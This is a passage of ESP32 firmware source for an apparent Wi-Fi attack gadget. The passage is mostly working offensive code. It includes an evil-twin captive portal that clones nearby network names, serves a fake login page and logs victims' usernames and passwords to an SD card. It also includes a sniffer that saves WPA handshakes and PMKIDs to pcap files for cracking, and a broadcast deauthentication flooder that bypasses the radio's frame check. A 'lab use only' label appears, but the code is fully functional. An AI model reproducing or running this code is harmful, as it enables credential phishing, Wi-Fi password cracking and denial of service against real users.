  for (int p = 0; p < 4 && cloneListCount < MAX_CLONE_TARGETS; p++) {
    strncpy(cloneList[cloneListCount].ssid, defaultPortalPresets[p], 32);
    cloneList[cloneListCount].ssid[32] = '\0';
    cloneList[cloneListCount].channel = 6;
    cloneList[cloneListCount].rssi = 0;
    cloneList[cloneListCount].isLiveScan = false;
    cloneListCount++;
  }
  portalCursor = 0;
}

void logLootToSD(const char* ssid, const String& u, const String& p) {
  if (!sdLootReady) return;
  File f = SD.open("/loot.txt", FILE_APPEND);
  if (f) {
    f.printf("[%lu ms] SSID:%s | USER:%s | PASS:%s\n", millis(), ssid, u.c_str(), p.c_str());
    f.close();
  }
}

void handlePortalRoot() {
  String targetSsid = String(cloneList[activeCloneIdx].ssid);

  if (sdLootReady && SD.exists("/portal.html")) {
    File hf = SD.open("/portal.html", FILE_READ);
    if (hf && hf.size() < 12288) {
      String customHtml = hf.readString();
      hf.close();
      customHtml.replace("%SSID%", targetSsid);
      portalWeb.send(200, "text/html", customHtml);
      return;
    }
    if (hf) hf.close();
  }

  String html = FPSTR(PORTAL_HTML_FALLBACK);
  html.replace("%SSID%", targetSsid);
  portalWeb.send(200, "text/html", html);
}

void handlePortalLogin() {
  String u = portalWeb.hasArg("user") ? portalWeb.arg("user") : "";
  String p = portalWeb.hasArg("pass") ? portalWeb.arg("pass") : "";

  if (u.length() > 0 || p.length() > 0) {
    portalHitCount++;
    strncpy(lastCapturedUser, u.c_str(), 23);
    lastCapturedUser[23] = '\0';
    strncpy(lastCapturedPass, p.c_str(), 23);
    lastCapturedPass[23] = '\0';
    logLootToSD(cloneList[activeCloneIdx].ssid, u, p);
  }

  portalWeb.send(200, "text/html",
    "<html><body style='background:#0f172a;color:#38bdf8;font-family:Arial;text-align:center;padding-top:60px;'>"
    "<h3>Session Verified</h3><p style='color:#94a3b8;'>Credentials logged to lab audit.</p></body></html>");
}

void launchClonedAP(int idx) {
  activeCloneIdx = idx;
  portalHitCount = 0;
  strcpy(lastCapturedUser, "WAITING...");
  strcpy(lastCapturedPass, "---");

  WiFi.mode(WIFI_AP);
  IPAddress apIP(192, 168, 4, 1);
  WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0));
  int ch = constrain(cloneList[activeCloneIdx].channel, 1, 13);
  WiFi.softAP(cloneList[activeCloneIdx].ssid, nullptr, ch);

  portalDns.start(53, "*", apIP);

  portalWeb.on("/", handlePortalRoot);
  portalWeb.on("/login", HTTP_POST, handlePortalLogin);
  portalWeb.on("/generate_204", handlePortalRoot);
  portalWeb.on("/hotspot-detect.html", handlePortalRoot);
  portalWeb.on("/connecttest.txt", handlePortalRoot);
  portalWeb.onNotFound(handlePortalRoot);
  portalWeb.begin();

  portalSelectMode = false;
}

void initCaptivePortal() {
  portalActive = true;
  portalSelectMode = true;
  sdLootReady = SD.begin(SD_CS);
  sdCustomHtmlReady = (sdLootReady && SD.exists("/portal.html"));

  oled.clearBuffer();
  oled.setFont(u8g2_font_6x10_tf);
  oled.drawStr(0, 10, "TARGET CLONER");
  oled.drawStr(0, 28, "Scanning live APs...");
  oled.sendBuffer();

  scanCloneTargets();
}

void stopCaptivePortal() {
  if (!portalActive) return;
  portalWeb.stop();
  portalDns.stop();
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
  portalActive = false;
}

void updateCaptivePortal(int btn) {
  if (!portalActive) return;

  if (portalSelectMode) {
    if (btn == 0 && cloneListCount > 0) {
      portalCursor = (portalCursor + cloneListCount - 1) % cloneListCount;
    } else if (btn == 1 && cloneListCount > 0) {
      portalCursor = (portalCursor + 1) % cloneListCount;
    } else if (btn == 2 && cloneListCount > 0) {
      launchClonedAP(portalCursor);
    }
    return;
  }

  if (btn == 0 || btn == 1) {
    portalWeb.stop();
    portalDns.stop();
    WiFi.softAPdisconnect(true);
    portalSelectMode = true;
    scanCloneTargets();
    return;
  } else if (btn == 2) {
    strcpy(lastCapturedUser, "CLEARED");
    strcpy(lastCapturedPass, "---");
  }

  portalDns.processNextRequest();
  portalWeb.handleClient();
}

void drawCaptivePortal() {
  oled.clearBuffer();
  oled.setFont(u8g2_font_6x10_tf);

  if (portalSelectMode) {
    oled.drawStr(0, 10, "SELECT CLONE TARGET");
    oled.drawStr(104, 10, sdCustomHtmlReady ? "[HT]" : (sdLootReady ? "[SD]" : "[--]"));
    oled.drawHLine(0, 12, 128);

    int top = max(0, portalCursor - 3);
    for (int i = top; i < min(cloneListCount, top + 4); i++) {
      char row[26];
      char shortSsid[15];
      strncpy(shortSsid, cloneList[i].ssid, 14);
      shortSsid[14] = '\0';
      if (cloneList[i].isLiveScan) {
        snprintf(row, sizeof(row), "%c%-14s C%d", (i == portalCursor ? '>' : ' '), shortSsid, cloneList[i].channel);
      } else {
        snprintf(row, sizeof(row), "%c%-14s PR", (i == portalCursor ? '>' : ' '), shortSsid);
      }
      oled.drawStr(0, 23 + ((i - top) * 11), row);
    }
    oled.sendBuffer();
    return;
  }

  oled.drawStr(0, 10, "CLONE ACTIVE");
  oled.drawStr(86, 10, sdCustomHtmlReady ? "[HTML]" : (sdLootReady ? " [SD]" : " [--]"));
  oled.drawHLine(0, 12, 128);

  char line1[26];
  snprintf(line1, sizeof(line1), "AP: %s", cloneList[activeCloneIdx].ssid);
  oled.drawStr(0, 23, line1);

  char line2[26];
  snprintf(line2, sizeof(line2), "CH:%d  CLI:%d  HITS:%d",
           cloneList[activeCloneIdx].channel, WiFi.softAPgetStationNum(), portalHitCount);
  oled.drawStr(0, 34, line2);

  oled.drawHLine(0, 37, 128);
  char uLine[26], pLine[26];
  snprintf(uLine, sizeof(uLine), "U: %s", lastCapturedUser);
  snprintf(pLine, sizeof(pLine), "P: %s", lastCapturedPass);
  oled.drawStr(0, 49, uLine);
  oled.drawStr(0, 61, pLine);

  oled.sendBuffer();
}

// =========================================================================
// PAGE 15: 802.11 AUDIT + WIRESHARK .PCAP RECORDER (MICROSD)
// =========================================================================
bool wifiAuditActive = false;
bool pcapRecording = false;
bool pcapSdReady = false;
File pcapFile;
char pcapFileName[24] = "NO_SD_CARD";

int auditChannel = 1;
unsigned long lastChanHop = 0;
uint32_t deauthFrameCount = 0;
uint32_t eapolFrameCount = 0;
uint32_t pmkidFrameCount = 0;
uint32_t pcapSavedPackets = 0;
char lastAlertType[20] = "SCANNING CH 1-13";
char lastTargetBssid[18] = "--:--:--:--:--:--";

#define PCAP_RING_SLOTS 16
#define PCAP_MAX_PKT_LEN 384

struct PcapSlot {
  uint32_t tsSec;
  uint32_t tsUsec;
  uint16_t origLen;
  uint16_t inclLen;
  uint8_t data[PCAP_MAX_PKT_LEN];
};

PcapSlot pcapRing[PCAP_RING_SLOTS];
volatile uint8_t pcapHead = 0;
volatile uint8_t pcapTail = 0;

void IRAM_ATTR enqueuePcapPacket(const uint8_t* payload, uint16_t sigLen) {
  uint8_t nextHead = (pcapHead + 1) % PCAP_RING_SLOTS;
  if (nextHead == pcapTail) return;

  uint32_t nowUs = micros();
  uint16_t copyLen = (sigLen > PCAP_MAX_PKT_LEN) ? PCAP_MAX_PKT_LEN : sigLen;

  pcapRing[pcapHead].tsSec = nowUs / 1000000UL;
  pcapRing[pcapHead].tsUsec = nowUs % 1000000UL;
  pcapRing[pcapHead].origLen = sigLen;
  pcapRing[pcapHead].inclLen = copyLen;
  memcpy(pcapRing[pcapHead].data, payload, copyLen);
  pcapHead = nextHead;
}

void writePcapGlobalHeader(File& f) {
  uint32_t magic = 0xA1B2C3D4;
  uint16_t vMaj = 2, vMin = 4;
  int32_t thisZone = 0;
  uint32_t sigFigs = 0;
  uint32_t snapLen = PCAP_MAX_PKT_LEN;
  uint32_t network = 105;

  f.write((uint8_t*)&magic, 4);
  f.write((uint8_t*)&vMaj, 2);
  f.write((uint8_t*)&vMin, 2);
  f.write((uint8_t*)&thisZone, 4);
  f.write((uint8_t*)&sigFigs, 4);
  f.write((uint8_t*)&snapLen, 4);
  f.write((uint8_t*)&network, 4);
  f.flush();
}

void openNextPcapFile() {
  if (!pcapSdReady) return;
  for (int idx = 1; idx < 1000; idx++) {
    snprintf(pcapFileName, sizeof(pcapFileName), "/cap_%03d.pcap", idx);
    if (!SD.exists(pcapFileName)) {
      pcapFile = SD.open(pcapFileName, FILE_WRITE);
      if (pcapFile) {
        writePcapGlobalHeader(pcapFile);
        pcapRecording = true;
      }
      return;
    }
  }
}

void IRAM_ATTR wifiAuditSnifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!wifiAuditActive || (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA)) return;

  const wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* payload = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 24) return;

  uint8_t fc0 = payload[0];
  uint8_t fc1 = payload[1];
  uint8_t frameType = (fc0 >> 2) & 0x03;
  uint8_t frameSubType = (fc0 >> 4) & 0x0F;
  bool isProtected = (fc1 & 0x40) != 0;
  bool saveToPcap = false;

  if (frameType == 0) {
    if (frameSubType == 0x08) {
      static uint8_t beaconDiv = 0;
      if ((++beaconDiv & 0x0F) == 0) saveToPcap = true;
    } else if (frameSubType == 0x0C || frameSubType == 0x0A) {
      deauthFrameCount++;
      saveToPcap = true;
      snprintf(lastAlertType, sizeof(lastAlertType), isProtected ? "PMF DEAUTH" : "DEAUTH DETECTED");
      snprintf(lastTargetBssid, sizeof(lastTargetBssid), "%02X:%02X:%02X:%02X:%02X:%02X",
               payload[16], payload[17], payload[18], payload[19], payload[20], payload[21]);
    }
  } else if (frameType == 2 && len >= 34) {
    int llcOffset = (frameSubType & 0x08) ? 26 : 24;
    if (len >= llcOffset + 8 && payload[llcOffset + 6] == 0x88 && payload[llcOffset + 7] == 0x8E) {
      eapolFrameCount++;
      saveToPcap = true;

      bool hasPmkid = false;
      for (int i = llcOffset + 8; i + 4 < len; i++) {
        if (payload[i] == 0x00 && payload[i + 1] == 0x0F && payload[i + 2] == 0xAC && payload[i + 3] == 0x04) {
          hasPmkid = true;
          pmkidFrameCount++;
          break;
        }
      }

      snprintf(lastAlertType, sizeof(lastAlertType), hasPmkid ? "PMKID CAPTURED!" : "EAPOL HANDSHAKE!");
      snprintf(lastTargetBssid, sizeof(lastTargetBssid), "%02X:%02X:%02X:%02X:%02X:%02X",
               payload[16], payload[17], payload[18], payload[19], payload[20], payload[21]);
    }
  }

  if (saveToPcap && pcapRecording) {
    enqueuePcapPacket(payload, (uint16_t)len);
  }
}

void flushPcapRingToSD() {
  if (!pcapRecording || !pcapFile) return;
  while (pcapTail != pcapHead) {
    PcapSlot& s = pcapRing[pcapTail];
    uint32_t recHdr[4] = { s.tsSec, s.tsUsec, s.inclLen, s.origLen };
    pcapFile.write((uint8_t*)recHdr, 16);
    pcapFile.write(s.data, s.inclLen);
    pcapSavedPackets++;
    pcapTail = (pcapTail + 1) % PCAP_RING_SLOTS;
  }
  static unsigned long lastFlush = 0;
  if (millis() - lastFlush > 1500) {
    pcapFile.flush();
    lastFlush = millis();
  }
}

void initWifiAudit() {
  wifiAuditActive = true;
  deauthFrameCount = 0;
  eapolFrameCount = 0;
  pmkidFrameCount = 0;
  pcapSavedPackets = 0;
  pcapHead = 0;
  pcapTail = 0;
  auditChannel = 1;
  strcpy(lastAlertType, "SCANNING CH 1-13");
  strcpy(lastTargetBssid, "--:--:--:--:--:--");

  pcapSdReady = SD.begin(SD_CS);
  if (pcapSdReady) {
    openNextPcapFile();
  } else {
    pcapRecording = false;
    strcpy(pcapFileName, "NO_SD_CARD");
  }

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&wifiAuditSnifferCb);
  esp_wifi_set_channel(auditChannel, WIFI_SECOND_CHAN_NONE);
}

void stopWifiAudit() {
  if (!wifiAuditActive) return;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  flushPcapRingToSD();
  if (pcapFile) {
    pcapFile.flush();
    pcapFile.close();
  }
  pcapRecording = false;
  WiFi.mode(WIFI_OFF);
  wifiAuditActive = false;
}

void updateWifiAudit(int btn) {
  if (!wifiAuditActive) return;

  if (btn == 2) {
    flushPcapRingToSD();
    if (pcapFile) {
      pcapFile.flush();
      pcapFile.close();
    }
    pcapRecording = false;
    deauthFrameCount = 0;
    eapolFrameCount = 0;
    pmkidFrameCount = 0;
    pcapSavedPackets = 0;
    if (pcapSdReady) openNextPcapFile();
    strcpy(lastAlertType, "NEW PCAP STARTED");
  } else if (btn == 0 || btn == 1) {
    auditChannel = (btn == 0) ? (auditChannel % 13) + 1 : (auditChannel == 1 ? 13 : auditChannel - 1);
    esp_wifi_set_channel(auditChannel, WIFI_SECOND_CHAN_NONE);
    lastChanHop = millis() + 6000;
  }

  if (millis() > lastChanHop && millis() - lastChanHop > 350) {
    auditChannel = (auditChannel % 13) + 1;
    esp_wifi_set_channel(auditChannel, WIFI_SECOND_CHAN_NONE);
    lastChanHop = millis();
  }

  flushPcapRingToSD();
}

void drawWifiAudit() {
  oled.clearBuffer();
  oled.setFont(u8g2_font_6x10_tf);

  char hdr[24];
  snprintf(hdr, sizeof(hdr), "PCAP AUDIT   CH:%02d", auditChannel);
  oled.drawStr(0, 10, hdr);
  oled.drawHLine(0, 12, 128);

  char row1[26], row2[26];
  snprintf(row1, sizeof(row1), "%s  PKT:%lu", pcapFileName, (unsigned long)pcapSavedPackets);
  snprintf(row2, sizeof(row2), "EAPOL:%lu PMKID:%lu DA:%lu",
           (unsigned long)eapolFrameCount, (unsigned long)pmkidFrameCount, (unsigned long)deauthFrameCount);
  oled.drawStr(0, 23, row1);
  oled.drawStr(0, 34, row2);

  oled.drawHLine(0, 37, 128);
  oled.drawStr(0, 49, lastAlertType);
  oled.drawStr(0, 61, lastTargetBssid);

  oled.sendBuffer();
}

// =========================================================================
// PAGE 16: 2.4GHz WI-FI DEAUTH TESTER (AUTHORIZED LAB USE ONLY)
// =========================================================================
#define MAX_DEAUTH_APS 16

struct DeauthApEntry {
  char ssid[19];
  uint8_t bssid[6];
  int channel;
  int rssi;
};

DeauthApEntry deauthApList[MAX_DEAUTH_APS];
int deauthApCount = 0;
int deauthCursor = 0;
bool deauthFiring = false;
bool deauthRadioReady = false;
uint32_t deauthSentCount = 0;
int deauthLastErr = 0;
unsigned long lastDeauthPulse = 0;

void prepareDeauthRadio(int ch) {
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false);
  esp_wifi_set_mode(WIFI_MODE_STA);
  esp_err_t st = esp_wifi_start();
  if (st != ESP_OK && st != ESP_ERR_WIFI_CONN) {
    deauthLastErr = (int)st;
    deauthRadioReady = false;
    return;
  }
  esp_wifi_set_promiscuous(true);
  if (ch >= 1 && ch <= 13) {
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  }
  deauthRadioReady = true;
}

void scanDeauthAps() {
  deauthFiring = false;
  deauthRadioReady = false;
  deauthApCount = 0;
  deauthCursor = 0;

  header("WiFi Deauth");
  line(0, "Scanning 2.4GHz...");
  finish();

  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false);
  delay(20);

  int n = WiFi.scanNetworks(false, true, false, 200);
  for (int i = 0; i < n && deauthApCount < MAX_DEAUTH_APS; i++) {
    String s = WiFi.SSID(i);
    if (s.length() == 0) s = "<Hidden>";
    s.substring(0, 16).toCharArray(deauthApList[deauthApCount].ssid, sizeof(deauthApList[deauthApCount].ssid));
    uint8_t* mac = WiFi.BSSID(i);
    if (mac) {
      memcpy(deauthApList[deauthApCount].bssid, mac, 6);
    } else {
      memset(deauthApList[deauthApCount].bssid, 0, 6);
    }
    deauthApList[deauthApCount].channel = WiFi.channel(i);
    deauthApList[deauthApCount].rssi = WiFi.RSSI(i);
    deauthApCount++;
  }
  WiFi.scanDelete();

  prepareDeauthRadio(deauthApCount > 0 ? deauthApList[0].channel : 1);
}

void initWifiDeauth() {
  deauthFiring = false;
  deauthRadioReady = false;
  deauthSentCount = 0;
  deauthLastErr = 0;
  lastDeauthPulse = 0;

  esp_wifi_set_csi(false);
  esp_wifi_set_promiscuous(false);
  scanDeauthAps();
}

void stopWifiDeauth() {
  deauthFiring = false;
  deauthRadioReady = false;
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
}

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

void sendBroadcastDeauth(const uint8_t* bssid, int ch) {
  if (!deauthRadioReady) {
    prepareDeauthRadio(ch);
  } else if (ch >= 1 && ch <= 13) {
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  }

  uint8_t pkt[26] = {
    0xC0, 0x00,
    0x3A, 0x01,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5],
    bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5],
    0x00, 0x00,
    0x07, 0x00
  };

  deauthLastErr = esp_wifi_80211_tx(WIFI_IF_STA, pkt, sizeof(pkt), false);
  if (deauthLastErr == 0) {
    deauthSentCount++;
  }
}

void updateWifiDeauth(int btn) {
  if (btn == 0 && deauthApCount > 0 && !deauthFiring) {
    deauthCursor = (deauthCursor + deauthApCount - 1) % deauthApCount;
    esp_wifi_set_channel(deauthApList[deauthCursor].channel, WIFI_SECOND_CHAN_NONE);
  } else if (btn == 1 && deauthApCount > 0 && !deauthFiring) {
    deauthCursor = (deauthCursor + 1) % deauthApCount;
    esp_wifi_set_channel(deauthApList[deauthCursor].channel, WIFI_SECOND_CHAN_NONE);
  } else if (btn == 2) {
    if (deauthApCount > 0) {
      deauthFiring = !deauthFiring;
      if (deauthFiring) {
        prepareDeauthRadio(deauthApList[deauthCursor].channel);
      }
    } else {
      scanDeauthAps();
    }
  }

  if (deauthFiring && deauthApCount > 0 && (millis() - lastDeauthPulse >= 100)) {
    lastDeauthPulse = millis();
    sendBroadcastDeauth(deauthApList[deauthCursor].bssid, deauthApList[deauthCursor].channel);
  }
}

void drawWifiDeauth() {
  header("WiFi Deauth");
  if (deauthApCount == 0) {
    line(0, "No 2.4GHz APs found");
    line(1, "OK: Rescan");
    line(3, "BACK: Exit");
    finish();
    return;
  }

  DeauthApEntry& ap = deauthApList[deauthCursor];
  line(0, String(ap.ssid) + " C" + String(ap.channel));
  line(1, deauthFiring ? "STATE: FIRING" : "STATE: IDLE (UP/DN)");
  line(2, "TX:" + String(deauthSentCount) + " ERR:" + String(deauthLastErr));
  line(3, deauthFiring ? "OK: Stop  BACK: Exit" : "OK: Start BACK: Exit");
  finish();
}